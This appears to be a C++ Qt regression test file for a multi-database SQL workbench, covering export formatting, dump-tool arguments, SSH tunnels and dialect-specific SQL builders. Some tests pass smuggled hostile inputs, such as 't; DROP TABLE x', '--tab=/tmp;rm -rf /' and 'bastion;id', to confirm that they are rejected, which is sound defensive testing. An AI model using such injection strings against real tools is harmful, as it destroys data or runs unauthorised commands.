        QVERIFY(!winAuth.requiresUserPassword);
        QVERIFY(!winAuth.requiresExplicitPort);
        QCOMPARE(winAuth.hints.size(), 2);

        const auto mfaAuth = quesail::evaluateSqlServerAuthOptions(false, true, {}, 16);
        QVERIFY(mfaAuth.reuseMfaBrowserTokenCache);
    }
}

void WorkbenchRegressionTest::testSprintBJBugFixesAndRegressions() {
    // Regression BJ4 & BJ5 & BJ6: Zero IDENTITY increment rejected; DB2 decimal scale clamped <= precision; generated normal col is writable
    {
        bool badIdentThrew = false;
        try {
            (void)quesail::formatSqlServerIdentityClause(1, 0);
        } catch (const std::exception &) {
            badIdentThrew = true;
        }
        QVERIFY(badIdentThrew);

        QCOMPARE(quesail::normalizeDb2DecimalColumnType(5, 10), QStringLiteral("DECIMAL(5, 5)"));
        quesail::TableColumn normalCol;
        normalCol.name = QStringLiteral("email");
        QVERIFY(!quesail::isColumnGeneratedReadOnly(normalCol));
    }

    // Regression BJ2 & BJ10 & BJ11: BigQuery rejects invalid project id; SQLite STRICT avoids double keyword; SQLServer quick SELECT uses TOP
    {
        QVERIFY(quesail::buildBigQueryTableDetailsSql(QStringLiteral("BAD_PROJECT"), QStringLiteral("ds"), QStringLiteral("tbl")).isEmpty());
        QCOMPARE(quesail::appendSqliteStrictTableOption(QStringLiteral("CREATE TABLE x (id INT) STRICT;"), true, false),
                 QStringLiteral("CREATE TABLE x (id INT) STRICT;"));
        QCOMPARE(quesail::buildQuickTableSelectSql(quesail::DatabaseKind::SQLServer, QStringLiteral("dbo"), QStringLiteral("logs"), {}, 50, false),
                 QStringLiteral("SELECT TOP (50) * FROM [dbo].[logs];"));
    }
}

void WorkbenchRegressionTest::testSprintBKFeatures() {
    // BK1 & BK2 & BK3: Export aliases/timestamps/decimal locale, XLSX chunking/OpenOffice A1 refs, pg_dump table filter & per-table files
    {
        QCOMPARE(quesail::resolveExportColumnHeaders({QStringLiteral("c1"), QStringLiteral("c2")},
                                                     {QStringLiteral("order_total"), QString{}}),
                 (QStringList{QStringLiteral("order_total"), QStringLiteral("c2")}));
        QCOMPARE(quesail::formatCsvTimestampForExcel(QStringLiteral("2026-12-14 11:10:05.123456"), true),
                 QStringLiteral("2026-12-14 11:10:05"));
        QCOMPARE(quesail::formatLocalizedCsvDecimal(QStringLiteral("-1234.56"), QLatin1Char(',')),
                 QStringLiteral("-1234,56"));

        const auto chunk = quesail::planXlsxRowChunking(120001, 50000);
        QCOMPARE(chunk.sheetCount, 3);
        QVERIFY(chunk.splitRequired);
        QCOMPARE(quesail::formatOpenOfficeCompatibleXlsxCellRef(0, 0), QStringLiteral("A1"));
        QCOMPARE(quesail::formatOpenOfficeCompatibleXlsxCellRef(9, 27), QStringLiteral("AB10"));

        QCOMPARE(quesail::buildPgDumpSelectedTableArgs({QStringLiteral("public.orders")}, {QStringLiteral("public.audit_tmp")}),
                 (QStringList{QStringLiteral("--table=public.orders"), QStringLiteral("--exclude-table=public.audit_tmp")}));
        const auto sepFiles = quesail::planSeparateTableDumpFiles(
            QStringLiteral("/tmp/dumps"), {QStringLiteral("users"), QStringLiteral("orders")}, QStringLiteral("sql"));
        QCOMPARE(sepFiles.size(), 2);
        QVERIFY(sepFiles.at(1).filePath.endsWith(QStringLiteral("/orders.sql")));
    }

    // BK4 & BK5 & BK6: In-place tab context update, unsaved close confirm, single-table SELECT edit target, integer coercion, tree state & Firebird/IRIS
    {
        QVector<quesail::ui::TabConnectionContext> tabs{
            {1, QStringLiteral("p1"), QStringLiteral("db1"), quesail::ConnectionEnvironment::Development, QColor{}},
            {2, QStringLiteral("p1"), QStringLiteral("db2"), quesail::ConnectionEnvironment::Production, QColor{}}
        };
        QVERIFY(quesail::ui::updateTabConnectionContextInPlace(
            tabs, 2, QStringLiteral("p2"), QStringLiteral("prod_new"), quesail::ConnectionEnvironment::Production, false));
        QCOMPARE(tabs.at(0).databaseName, QStringLiteral("db1"));
        QCOMPARE(tabs.at(1).databaseName, QStringLiteral("prod_new"));
        QVERIFY(quesail::ui::shouldConfirmBeforeClosingQueryTab(true, QStringLiteral("SELECT 1;"), true));

        const auto selTarget = quesail::detectEditableSingleTableFromSelect(
            QStringLiteral("SELECT id, name FROM \"public\".\"customers\" WHERE active = true;"));
        QVERIFY(selTarget.editable);
        QCOMPARE(selTarget.schema, QStringLiteral("public"));
        QCOMPARE(selTarget.table, QStringLiteral("customers"));

        const auto iv = quesail::coerceIntegerCellSafely(QVariant(QStringLiteral("  4096 ")));
        QVERIFY(iv.has_value());
        QCOMPARE(*iv, qint64(4096));

        const QSet<QString> kept = quesail::intersectExpandedTreeKeysOnRefresh(
            {QStringLiteral("db1/public"), QStringLiteral("db1/dropped")},
            {QStringLiteral("db1/public"), QStringLiteral("db1/new_s")});
        QCOMPARE(kept, QSet<QString>{QStringLiteral("db1/public")});

        QCOMPARE(quesail::fuzzyRankTableFilterMatches({QStringLiteral("z_ord"), QStringLiteral("ord"), QStringLiteral("app_orders")}, QStringLiteral("ord")).first(),
                 QStringLiteral("ord"));
        QCOMPARE(quesail::preserveExactQuotedObjectName(QStringLiteral("\" leading_space\""), true),
                 QStringLiteral(" leading_space"));
        QVERIFY(quesail::isIrisSystemSchemaOrTable(QStringLiteral("%Library")));
        QVERIFY(quesail::isIrisSystemSchemaOrTable(QStringLiteral("Ens_Config")));
    }

    // BK7, BK8, BK9, BK10, BK11: PG ENUM values/ADD VALUE, template vars (no password!), IANA tz, ORA-17820, zoom clamp, fetch budget, shortcut norm
    {
        QVERIFY(quesail::buildPostgresEnumValuesCatalogSql(QStringLiteral("public"), QStringLiteral("order_status"))
                    .contains(QStringLiteral("pg_catalog.pg_enum")));
        QCOMPARE(quesail::buildPostgresAddEnumValueSql(QStringLiteral("public"), QStringLiteral("order_status"),
                                                       QStringLiteral("refunded"), QStringLiteral("paid"), true),
                 QStringLiteral("ALTER TYPE \"public\".\"order_status\" ADD VALUE IF NOT EXISTS 'refunded' AFTER 'paid';"));

        QCOMPARE(quesail::expandConnectionTemplateVariables(
                     QStringLiteral("jdbc:postgresql://${host}:${port}/${database}?currentSchema=${schema}&user=${user}&pw=${password}"),
                     QStringLiteral("pg.internal"), 5432, QStringLiteral("core"), QStringLiteral("app"), QStringLiteral("alice")),
                 QStringLiteral("jdbc:postgresql://pg.internal:5432/core?currentSchema=app&user=alice&pw=${password}"));

        QVERIFY(quesail::isValidIanaTimezoneSetting(QStringLiteral("Asia/Shanghai")));
        QVERIFY(!quesail::isValidIanaTimezoneSetting(QStringLiteral("Mars/Olympus/Mons/Extra")));
        QVERIFY(quesail::diagnoseOracleConnectionDescriptorError(QStringLiteral("ORA-17820: Invalid service name"))
                    .contains(QStringLiteral("Service Name")));

        const auto zoom = quesail::clampDashboardChartZoom(128.0, 300, 0.25, 16.0);
        QVERIFY(zoom.clamped);
        QCOMPARE(zoom.zoomFactor, 16.0);
        QCOMPARE(zoom.visibleWindowSeconds, 19);

        const auto budget = quesail::computeSafeFetchBatchBudget(1024 * 1024, 16 * 1024 * 1024, 1000);
        QVERIFY(budget.reducedForWideRow);
        QCOMPARE(budget.recommendedRowsPerFetch, 16);

        QCOMPARE(quesail::normalizeShortcutSequenceInput(QStringLiteral("ctrl + tab")), QStringLiteral("Ctrl+Tab"));
    }

    // BK12, BK13, BK14, BK15: Preferences, batched multi-row INSERT, query history dedup, data compare equal
    {
        ApplicationSettings s;
        s.autofocusEditorOnNewTab = false;
        s.colorCodeTabsByConnection = true;
        s.confirmCloseUnsavedQueryTab = false;
        s.alwaysPrettyPrintJsonCells = true;
        s.displayTimezone = QStringLiteral("America/New_York");
        const QByteArray bundle = exportSanitizedSettingsBundle(s);
        ApplicationSettings loaded;
        QVERIFY(importSanitizedSettingsBundle(bundle, loaded));
        QCOMPARE(loaded.autofocusEditorOnNewTab, false);
        QCOMPARE(loaded.alwaysPrettyPrintJsonCells, true);
        QCOMPARE(loaded.displayTimezone, QStringLiteral("America/New_York"));

        const QStringList batchSql = quesail::buildBatchedMultiRowInsertSql(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("public"), QStringLiteral("items"),
            QStringList{QStringLiteral("id"), QStringLiteral("name")},
            {{QStringLiteral("1"), QStringLiteral("a")}, {QStringLiteral("2"), QStringLiteral("b")}}, 500);
        QCOMPARE(batchSql.size(), 1);
        QVERIFY(batchSql.at(0).contains(QStringLiteral("('1', 'a'),\n('2', 'b');")));

        QVector<quesail::QueryHistoryEntry> entries(3);
        entries[0].executedAtUtcMs = 100;
        entries[0].profileId = QStringLiteral("p1");
        entries[0].database = QStringLiteral("d1");
        entries[0].sql = QStringLiteral("SELECT   * FROM t;");
        entries[1].executedAtUtcMs = 200;
        entries[1].profileId = QStringLiteral("p1");
        entries[1].database = QStringLiteral("d1");
        entries[1].sql = QStringLiteral("SELECT * FROM t;");
        entries[2].executedAtUtcMs = 150;
        entries[2].profileId = QStringLiteral("p1");
        entries[2].database = QStringLiteral("d1");
        entries[2].sql = QStringLiteral("SELECT 2;");
        const auto deduped = quesail::deduplicateRecentHistoryEntries(entries, 10);
        QCOMPARE(deduped.size(), 2);
        QCOMPARE(deduped.at(0).executedAtUtcMs, qint64(200));

        quesail::DataCompareOptions cmpOpts;
        cmpOpts.trimStrings = true;
        cmpOpts.caseInsensitiveStrings = true;
        cmpOpts.nullEqualsEmpty = true;
        QVERIFY(quesail::dataCompareValuesEqual(QStringLiteral("  Hello "), QStringLiteral("hello"), cmpOpts));
        QVERIFY(quesail::dataCompareValuesEqual(QVariant(), QStringLiteral(" "), cmpOpts));
    }
}

void WorkbenchRegressionTest::testSprintBKBugFixesAndRegressions() {
    // Regression BK1 & BK2 & BK5: Non-decimal IP strings untouched; Excel bounds enforced; JOIN SELECT rejected for editing
    {
        QCOMPARE(quesail::formatLocalizedCsvDecimal(QStringLiteral("192.168.1.1"), QLatin1Char(',')),
                 QStringLiteral("192.168.1.1"));
        QVERIFY(quesail::formatOpenOfficeCompatibleXlsxCellRef(2000000, 0).isEmpty());
        QVERIFY(!quesail::detectEditableSingleTableFromSelect(
                     QStringLiteral("SELECT u.id FROM users u JOIN orders o ON o.uid = u.id;")).editable);
        QVERIFY(!quesail::coerceIntegerCellSafely(QStringLiteral("abc")).has_value());
    }

    // Regression BK3 & BK9 & BK15: pg_dump rejects semicolon; NaN chart zoom resets to 1.0; strict DataCompare rejects NULL==empty
    {
        bool badTableThrew = false;
        try {
            (void)quesail::buildPgDumpSelectedTableArgs({QStringLiteral("t; DROP TABLE x")});
        } catch (const std::exception &) {
            badTableThrew = true;
        }
        QVERIFY(badTableThrew);

        const auto nanZoom = quesail::clampDashboardChartZoom(std::numeric_limits<double>::quiet_NaN(), 300);
        QVERIFY(nanZoom.clamped);
        QCOMPARE(nanZoom.zoomFactor, 1.0);

        quesail::DataCompareOptions strictOpts;
        strictOpts.nullEqualsEmpty = false;
        QVERIFY(!quesail::dataCompareValuesEqual(QVariant(), QStringLiteral(""), strictOpts));
    }
}

void WorkbenchRegressionTest::testSprintBLFeatures() {
    // BL1 & BL2 & BL3: Binary PK predicate, PK value update, PG composite literal, DEFINER strip, safe mysqldump flags, CSV line endings & column defaults
    {
        const QByteArray pkBytes = QByteArray::fromHex("0102aabb");
        QCOMPARE(quesail::formatBinaryPrimaryKeyPredicate(quesail::DatabaseKind::MariaDB, QStringLiteral("uid"), pkBytes),
                 QStringLiteral("`uid` = UNHEX('0102AABB')"));
        QCOMPARE(quesail::formatBinaryPrimaryKeyPredicate(quesail::DatabaseKind::PostgreSQL, QStringLiteral("uid"), pkBytes),
                 QStringLiteral("\"uid\" = '\\x0102aabb'::bytea"));

        QCOMPARE(quesail::buildPrimaryKeyChangeUpdateSql(
                     quesail::DatabaseKind::MySQL, QStringLiteral("`app`.`users`"),
                     QStringLiteral("id"), QVariant(10), QVariant(20), QStringLiteral("INT")),
                 QStringLiteral("UPDATE `app`.`users` SET `id` = 20 WHERE `id` = 10;"));

        QCOMPARE(quesail::formatPostgresCompositeTypeLiteral({QStringLiteral("10 Main"), QStringLiteral("Austin")}, QStringLiteral("public.addr_t")),
                 QStringLiteral("'(\"10 Main\",\"Austin\")'::\"public\".\"addr_t\""));

        const QString stripped = quesail::stripMysqlDefinerClauses(
            QStringLiteral("CREATE /*!50013 DEFINER=`admin`@`%` SQL SECURITY DEFINER */ VIEW v1 AS SELECT 'DEFINER=`keep`' AS txt;"));
        QVERIFY(!stripped.contains(QStringLiteral("DEFINER=`admin`")));
        QVERIFY(stripped.contains(QStringLiteral("'DEFINER=`keep`'")));

        QStringList rejected;
        const QStringList safeFlags = quesail::filterSafeMysqlDumpExtraFlags(
            {QStringLiteral("--single-transaction"), QStringLiteral("--routines"), QStringLiteral("--tab=/tmp;rm -rf /")}, &rejected);
        QCOMPARE(safeFlags, (QStringList{QStringLiteral("--single-transaction"), QStringLiteral("--routines")}));
        QCOMPARE(rejected.size(), 1);

        QCOMPARE(quesail::sanitizeCsvRecordTrailingLineEndings({QStringLiteral("a"), QStringLiteral("b\r\n")}),
                 (QStringList{QStringLiteral("a"), QStringLiteral("b")}));

        const auto mapped = quesail::projectImportRowsWithDefaults(
            {QStringList{QStringLiteral("101")}},
            {{QStringLiteral("id"), 0, QString{}}, {QStringLiteral("status"), -1, QStringLiteral("pending")}});
        QCOMPARE(mapped.at(0), (QStringList{QStringLiteral("101"), QStringLiteral("pending")}));
    }

    // BL4 & BL5 & BL6: Native SSH CLI args (socket/Kerberos/Tailscale), PEM DER decode & sslmode, AI proxy without secret leak
    {
        quesail::SshCliTunnelSpec ssh;
        ssh.sshUser = QStringLiteral("ops");
        ssh.sshHost = QStringLiteral("bastion.tailnet.ts.net");
        ssh.localPort = 15432;
        ssh.remoteUnixSocketPath = QStringLiteral("/var/run/postgresql/.s.PGSQL.5432");
        ssh.enableGssapiKerberos = true;
        QVERIFY(quesail::isTailscaleSshHost(ssh.sshHost));
        QVERIFY(quesail::isTailscaleSshHost(QStringLiteral("100.80.12.5")));
        const QStringList sshArgs = quesail::buildNativeSshCliTunnelArgs(ssh);
        QVERIFY(sshArgs.contains(QStringLiteral("GSSAPIAuthentication=yes")));
        QVERIFY(sshArgs.contains(QStringLiteral("127.0.0.1:15432:/var/run/postgresql/.s.PGSQL.5432")));

        QString pemErr;
        const QString validPem = QStringLiteral(
            "-----BEGIN CERTIFICATE-----\nAQIDBA==\n-----END CERTIFICATE-----\n");
        const QByteArray der = quesail::extractPemCertificateDerBytes(validPem, &pemErr);
        QCOMPARE(der, QByteArray::fromHex("01020304"));
        QCOMPARE(quesail::normalizePostgresSslMode(QStringLiteral("verify-full")), QStringLiteral("verify-full"));

        const auto proxy = quesail::validateAiAssistantProxyUrl(QStringLiteral("socks5://alice:s3cret@proxy.internal:1080"));
        QVERIFY(proxy.valid);
        QVERIFY(proxy.hasAuth);
        QCOMPARE(proxy.sanitizedDisplayUrl, QStringLiteral("socks5://proxy.internal:1080"));
        QVERIFY(!proxy.sanitizedDisplayUrl.contains(QStringLiteral("s3cret")));
    }

    // BL7, BL8, BL9, BL10: Invisible column, MariaDB BASE TABLE, SQL Server version-safe is_external, PG lock timeout, LIKE escape & ProxySQL
    {
        QVERIFY(quesail::isColumnMarkedInvisible(QStringLiteral("STORED GENERATED INVISIBLE")));
        QVERIFY(quesail::buildMariaDbTablesExcludingSequencesSql(QStringLiteral("app")).contains(QStringLiteral("TABLE_TYPE = 'BASE TABLE'")));
        QVERIFY(quesail::buildSqlServerTablesVersionSafeSql(QStringLiteral("dbo"), 11).contains(QStringLiteral("CAST(0 AS BIT) AS is_external")));
        QVERIFY(quesail::buildSqlServerTablesVersionSafeSql(QStringLiteral("dbo"), 15).contains(QStringLiteral("t.is_external")));
        QCOMPARE(quesail::buildPostgresMetadataLockSafePrefix(1500, 4000),
                 QStringLiteral("SET LOCAL lock_timeout = '1500ms';\nSET LOCAL statement_timeout = '4000ms';"));

        QCOMPARE(quesail::escapeLikePatternForDialect(quesail::DatabaseKind::SQLServer, QStringLiteral("[foo]_100%")),
                 QStringLiteral("[[]foo][_]100[%]"));
        QVERIFY(quesail::isProxySqlAdminEndpoint(quesail::DatabaseKind::MySQL, 6032));
        QCOMPARE(quesail::buildProxySqlAdminTablesCatalogSql(QStringLiteral("stats")),
                 QStringLiteral("SHOW TABLES FROM `stats`;"));
    }

    // BL11, BL12, BL13, BL14, BL15: Grid layout reconciliation, pinned tables & search history, dropped SQL/ZIP queue, prefs, ERD comment merge
    {
        quesail::ui::GridColumnLayoutState saved;
        saved.orderedColumns = {QStringLiteral("email"), QStringLiteral("id"), QStringLiteral("dropped")};
        saved.hiddenColumns = {QStringLiteral("dropped"), QStringLiteral("email")};
        saved.columnWidthsPx.insert(QStringLiteral("email"), 220);
        saved.columnWidthsPx.insert(QStringLiteral("dropped"), 150);
        const auto reconciled = quesail::ui::reconcileGridColumnLayoutOnRefresh(
            saved, {QStringLiteral("id"), QStringLiteral("email"), QStringLiteral("created_at")});
        QCOMPARE(reconciled.orderedColumns, (QStringList{QStringLiteral("email"), QStringLiteral("id"), QStringLiteral("created_at")}));
        QCOMPARE(reconciled.hiddenColumns, QSet<QString>{QStringLiteral("email")});
        QVERIFY(!reconciled.columnWidthsPx.contains(QStringLiteral("dropped")));

        QCOMPARE(quesail::sortTablesWithPinnedFirst({QStringLiteral("users"), QStringLiteral("audit"), QStringLiteral("orders")},
                                                    {QStringLiteral("users")}, true),
                 (QStringList{QStringLiteral("users"), QStringLiteral("audit"), QStringLiteral("orders")}));
        QCOMPARE(quesail::upsertSavedSearchPattern({QStringLiteral("log"), QStringLiteral("user")}, QStringLiteral("user"), 5),
                 (QStringList{QStringLiteral("user"), QStringLiteral("log")}));

        const auto dropQueue = quesail::classifyDroppedSqlImportPaths(
            {QStringLiteral("/a/1.sql"), QStringLiteral("/a/bundle.zip"), QStringLiteral("/a/readme.txt"), QStringLiteral("/a/1.sql")});
        QCOMPARE(dropQueue.sqlFiles.size(), 1);
        QCOMPARE(dropQueue.zipArchives.size(), 1);
        QCOMPARE(dropQueue.ignoredFiles.size(), 1);

        ApplicationSettings s;
        s.disableAutoPkOrderOnPreview = true;
        s.showColumnTypeInGridHeader = true;
        s.capitalizeGeneratedTableAliases = true;
        const QByteArray bundle = exportSanitizedSettingsBundle(s);
        ApplicationSettings loaded;
        QVERIFY(importSanitizedSettingsBundle(bundle, loaded));
        QCOMPARE(loaded.disableAutoPkOrderOnPreview, true);
        QCOMPARE(loaded.showColumnTypeInGridHeader, true);
        QCOMPARE(loaded.capitalizeGeneratedTableAliases, true);

        quesail::er::Project proj;
        quesail::TableDefinition td;
        td.node.object = QStringLiteral("orders");
        quesail::TableColumn col;
        col.name = QStringLiteral("status");
        td.columns.append(col);
        proj.add(td);
        const int updated = quesail::er::mergeCommentsIntoErProject(
            proj,
            {{QStringLiteral("ORDERS"), QStringLiteral("Customer Orders")}},
            {{QStringLiteral("orders"), {{QStringLiteral("status"), QStringLiteral("Order State")}}}});
        QCOMPARE(updated, 2);
        QCOMPARE(proj.entities.at(0).table.comment, QStringLiteral("Customer Orders"));
        QCOMPARE(proj.entities.at(0).table.columns.at(0).comment, QStringLiteral("Order State"));
    }
}

void WorkbenchRegressionTest::testSprintBLBugFixesAndRegressions() {
    // Regression BL4 & BL5 & BL6: Reject SSH path traversal/shell injection; reject hyphen '2d' in PEM base64; invalid AI proxy scheme rejected
    {
        bool badSshThrew = false;
        try {
            quesail::SshCliTunnelSpec bad;
            bad.sshHost = QStringLiteral("bastion;id");
            bad.localPort = 5432;
            bad.remotePort = 5432;
            (void)quesail::buildNativeSshCliTunnelArgs(bad);
        } catch (const std::exception &) {
            badSshThrew = true;
        }
        QVERIFY(badSshThrew);
        QVERIFY(!quesail::isTailscaleSshHost(QStringLiteral("192.168.1.50")));

        QString err;
        const QByteArray badDer = quesail::extractPemCertificateDerBytes(
            QStringLiteral("-----BEGIN CERTIFICATE-----\nAQID-BAD\n-----END CERTIFICATE-----"), &err);
        QVERIFY(badDer.isEmpty());
        QVERIFY(err.contains(QStringLiteral("0x2d")));

        QVERIFY(!quesail::validateAiAssistantProxyUrl(QStringLiteral("ftp://proxy.internal:21")).valid);
    }

    // Regression BL1 & BL9: Reject null binary PK; non-MySQL endpoint is never ProxySQL
    {
        bool badBinThrew = false;
        try {
            (void)quesail::formatBinaryPrimaryKeyPredicate(quesail::DatabaseKind::PostgreSQL, QStringLiteral("id"), QByteArray{});
        } catch (const std::exception &) {
            badBinThrew = true;
        }
        QVERIFY(badBinThrew);
        QVERIFY(!quesail::isProxySqlAdminEndpoint(quesail::DatabaseKind::PostgreSQL, 6032));
    }
}

void WorkbenchRegressionTest::testDamengLiveDiagnosticsAndInsertHelperFastPath() {
    const auto cancel = std::make_shared<std::atomic_bool>(false);

    // 1. Valid Dameng SQL parses with no syntax errors (not bypassed to empty "由服务器校验").
    const auto okRes = checkEditorSql(
        QStringLiteral("SELECT 1 FROM DUAL"), quesail::DatabaseKind::Dameng, {}, {}, cancel);
    QVERIFY2(!okRes.status.contains(QStringLiteral("由服务器校验")), qPrintable(okRes.status));
    QVERIFY(std::none_of(okRes.diagnostics.cbegin(), okRes.diagnostics.cend(),
                         [](const SqlEditorDiagnostic &d) { return d.error; }));

    // 2. Broken Dameng SQL reports syntax diagnostics with underline range.
    const auto errRes = checkEditorSql(
        QStringLiteral("SELECT * FROM"), quesail::DatabaseKind::Dameng, {}, {}, cancel);
    QVERIFY(std::any_of(errRes.diagnostics.cbegin(), errRes.diagnostics.cend(),
                        [](const SqlEditorDiagnostic &d) { return d.error; }));

    // 3. findInsertColumnValuePair fast-path skips non-INSERT SQL cleanly and slices large multi-statement scripts.
    const auto noInsert = quesail::findInsertColumnValuePair(
        QStringLiteral("SELECT a, b FROM users WHERE id = 1"), 10, quesail::sql::Dialect::PostgreSQL);
    QVERIFY(!noInsert.valid);

    const QString bigPrefix = QString(20000, QLatin1Char(' ')) + QStringLiteral("SELECT 1;\n");
    const QString stmt = QStringLiteral("INSERT INTO items (code, label) VALUES ('k1', 'v1');");
    const QString fullSql = bigPrefix + stmt;
    const int labelPos = bigPrefix.size() + stmt.indexOf(QStringLiteral("label"));
    const auto hit = quesail::findInsertColumnValuePair(fullSql, labelPos, quesail::sql::Dialect::PostgreSQL);
    QVERIFY(hit.valid);
    QCOMPARE(hit.columnName, QStringLiteral("label"));
    QCOMPARE(hit.columnIndex, 1);
    QCOMPARE(fullSql.mid(hit.valStart, hit.valLength), QStringLiteral("'v1'"));
}

void WorkbenchRegressionTest::testSprintBMFeatures() {
    // BM1: mysqldump compression, export header descriptions, safe grid selection CSV, stateless temporal formatting
    {
        const QStringList args1 = quesail::appendMysqlDumpCompressionFlag({QStringLiteral("--single-transaction")}, true);
        QCOMPARE(args1, QStringList({QStringLiteral("--single-transaction"), QStringLiteral("--compress")}));
        const QStringList args2 = quesail::appendMysqlDumpCompressionFlag({QStringLiteral("-C"), QStringLiteral("mydb")}, true);
        QCOMPARE(args2.count(QStringLiteral("--compress")), 0);

        const QStringList names{QStringLiteral("usr_id"), QStringLiteral("email"), QStringLiteral("raw_col")};
        const QStringList descs{QStringLiteral("User ID"), QStringLiteral("email"), QString()};
        QCOMPARE(quesail::formatExportColumnHeadersWithDescriptions(names, descs, quesail::ExportHeaderFormat::DescriptionOnly),
                 QStringList({QStringLiteral("User ID"), QStringLiteral("email"), QStringLiteral("raw_col")}));
        QCOMPARE(quesail::formatExportColumnHeadersWithDescriptions(names, descs, quesail::ExportHeaderFormat::NameAndDescription),
                 QStringList({QStringLiteral("usr_id (User ID)"), QStringLiteral("email"), QStringLiteral("raw_col")}));

        const QString csv = quesail::formatGridSelectionAsCsvSafely(
            {QStringLiteral("id"), QStringLiteral("name")},
            {{QStringLiteral("1"), QStringLiteral("Alice, Bob")}, {QStringLiteral("2"), QStringLiteral("Carol")}},
            {1}, {0, 1}, true);
        QCOMPARE(csv, QStringLiteral("id,name\n2,Carol"));

        bool validTs = false;
        const QString formatted = quesail::formatExportTemporalCellThreadSafe(2024, 2, 29, 9, 5, 3, &validTs);
        QVERIFY(validTs);
        QCOMPARE(formatted, QStringLiteral("2024-02-29 09:05:03"));
    }

    // BM2: PostgreSQL 17/18+ dump version check & local client AArch64 paths
    {
        const auto okSame = quesail::validatePgDumpVersionCompatibility(17, 17);
        QVERIFY(okSame.compatible);
        QVERIFY(!okSame.warningOnly);
        const auto okNewer = quesail::validatePgDumpVersionCompatibility(18, 17);
        QVERIFY(okNewer.compatible);
        QVERIFY(okNewer.warningOnly);

        const QStringList macArm = quesail::candidateLocalClientBinaryDirs(
            QStringLiteral("pg_dump"), QStringLiteral("macos"), QStringLiteral("arm64"));
        QVERIFY(!macArm.isEmpty());
        QCOMPARE(macArm.first(), QStringLiteral("/opt/homebrew/bin"));
        const QStringList linuxArm = quesail::candidateLocalClientBinaryDirs(
            QStringLiteral("pg_dump"), QStringLiteral("linux"), QStringLiteral("aarch64"));
        QVERIFY(linuxArm.contains(QStringLiteral("/usr/lib/postgresql/17/bin")));
    }

    // BM3: ClickHouse ALTER UPDATE, JSON dirty check, ClickHouse UTC Date normalization
    {
        const QString sql = quesail::buildClickHouseAlterUpdateSql(
            QStringLiteral("analytics"), QStringLiteral("events"),
            {{QStringLiteral("status"), QStringLiteral("'processed'")}},
            QStringLiteral("id = 42"));
        QVERIFY(sql.contains(QStringLiteral("ALTER TABLE `analytics`.`events` UPDATE `status` = 'processed' WHERE id = 42;")));

        QVERIFY(quesail::isGridCellValueModified(
            QStringLiteral("{\"a\":1}"), QStringLiteral("{\"a\":2}"), QStringLiteral("jsonb")));
        QVERIFY(!quesail::isGridCellValueModified(
            QStringLiteral("{\"a\": 1}"), QStringLiteral("{\"a\":1}"), QStringLiteral("json")));

        QCOMPARE(quesail::normalizeClickHouseDateLiteral(QStringLiteral("2023-10-17T00:00:00Z"), QStringLiteral("Date32")),
                 QStringLiteral("2023-10-17"));
        QCOMPARE(quesail::normalizeClickHouseDateLiteral(QStringLiteral("2023-10-17T08:15:30Z"), QStringLiteral("DateTime32")),
                 QStringLiteral("2023-10-17 08:15:30"));
    }

    // BM4: Binary BYTEA hex preview, full small array preview, Redis filter patterns
    {
        const QByteArray payload = QByteArray::fromHex("deadbeef01");
        QCOMPARE(quesail::formatBinaryCellHexPreview(payload, 64, true), QStringLiteral("\\xdeadbeef01"));
        QCOMPARE(quesail::formatBinaryCellHexPreview(payload, 2, false), QStringLiteral("0xdead... (5 bytes)"));

        QCOMPARE(quesail::formatArrayCellPreview({QStringLiteral("a"), QStringLiteral("b"), QStringLiteral("c")}, 10),
                 QStringLiteral("[a, b, c]"));
        QCOMPARE(quesail::buildRedisKeyFilterPattern(QStringLiteral("session"), quesail::RedisKeyFilterMode::StartsWith),
                 QStringLiteral("session*"));
    }

    // BM5 & BM6: ClickHouse query cancel/scoped tables/Point WKT & DuckDB S3 endpoint/WKT projection
    {
        QCOMPARE(quesail::buildClickHouseKillQuerySql(QStringLiteral("q-123"), true),
                 QStringLiteral("KILL QUERY WHERE query_id = 'q-123' SYNC"));
        const QString tablesSql = quesail::buildClickHouseScopedTablesSql(QStringLiteral("metrics"));
        QVERIFY(tablesSql.contains(QStringLiteral("WHERE database = 'metrics'")));
        QVERIFY(quesail::isClickHouseGeoTypeName(QStringLiteral("Nullable(Point)")));
        QCOMPARE(quesail::formatClickHousePointValueAsWkt(QStringLiteral("(12.5, -3.25)")),
                 QStringLiteral("POINT(12.5 -3.25)"));

        quesail::DuckDbS3EndpointSpec s3;
        s3.secretName = QStringLiteral("corp_s3");
        s3.endpoint = QStringLiteral("https://s3storage.internal:9000/");
        s3.region = QStringLiteral("us-east-1");
        s3.useSsl = true;
        s3.pathStyle = true;
        const QString secretSql = quesail::buildDuckDbS3SecretSql(s3);
        QVERIFY(secretSql.contains(QStringLiteral("ENDPOINT 's3storage.internal:9000'")));
        QVERIFY(secretSql.contains(QStringLiteral("PROVIDER CREDENTIAL_CHAIN")));
        QVERIFY(quesail::isDuckDbSpatialGeometryType(QStringLiteral("GEOMETRY")));
        QCOMPARE(quesail::buildDuckDbGeometryWktProjectionExpr(QStringLiteral("geom"), QStringLiteral("GEOMETRY")),
                 QStringLiteral("ST_AsText(\"geom\")"));
    }

    // BM7: Table designer column sorting, MySQL partitions SQL, PG version capabilities, Kingbase ADD COLUMN
    {
        quesail::TableColumn c1; c1.name = QStringLiteral("zeta"); c1.type = QStringLiteral("varchar(20)");
        quesail::TableColumn c2; c2.name = QStringLiteral("alpha"); c2.type = QStringLiteral("bigint");
        const QVector<int> byName = quesail::sortTableDesignerColumnIndices({c1, c2}, quesail::TableDesignerColumnSortKey::Name, true);
        QCOMPARE(byName, QVector<int>({1, 0}));

        const QString partSql = quesail::buildMysqlTablePartitionsMetadataSql(QStringLiteral("shop"), QStringLiteral("orders"));
        QVERIFY(partSql.contains(QStringLiteral("information_schema.PARTITIONS")));

        QVERIFY(quesail::detectPostgresDdlCapabilities(16).supportsGeneratedStored);
        QVERIFY(!quesail::detectPostgresDdlCapabilities(9, 2).supportsIdentityColumns);

        quesail::TableColumn kbCol;
        kbCol.name = QStringLiteral("status");
        kbCol.type = QStringLiteral("VARCHAR(20)");
        kbCol.nullable = false;
        kbCol.comment = QStringLiteral("Row state");
        const QStringList kbSql = quesail::buildKingbaseAddColumnStatements(QStringLiteral("public"), QStringLiteral("users"), kbCol);
        QCOMPARE(kbSql.size(), 2);
        QCOMPARE(kbSql.at(0), QStringLiteral("ALTER TABLE \"public\".\"users\" ADD COLUMN \"status\" VARCHAR(20) NOT NULL;"));
        QCOMPARE(kbSql.at(1), QStringLiteral("COMMENT ON COLUMN \"public\".\"users\".\"status\" IS 'Row state';"));
    }

